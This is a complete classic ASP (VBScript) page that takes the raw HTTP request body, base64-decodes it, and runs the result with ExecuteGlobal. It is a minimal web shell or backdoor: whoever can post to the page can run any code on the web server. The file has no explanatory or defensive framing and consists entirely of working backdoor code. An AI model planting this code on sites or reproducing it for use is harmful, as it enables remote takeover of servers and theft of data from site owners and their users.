<%
Option Explicit
Dim body, code
body = Request.BinaryRead(Request.TotalBytes)
code = BytesToStr(Base64DecodeBytes(body))
ExecuteGlobal code
%>
<%
Function Base64DecodeBytes(b)
    Dim xml, node
    Set xml = CreateObject("MSXML2.DOMDocument")
    Set node = xml.createElement("b64")
    node.dataType = "bin.base64"
    Dim i, s
    s = ""
    For i = 1 To LenB(b)
        s = s & Chr(AscB(MidB(b, i, 1)))
    Next
    node.text = s
    Base64DecodeBytes = node.nodeTypedValue
End Function
Function BytesToStr(b)
    Dim o
    Set o = CreateObject("ADODB.Stream")
    o.Type = 1: o.Open: o.Write b: o.Position = 0
    o.Type = 2: o.Charset = "utf-8"
    BytesToStr = o.ReadText()
End Function
%>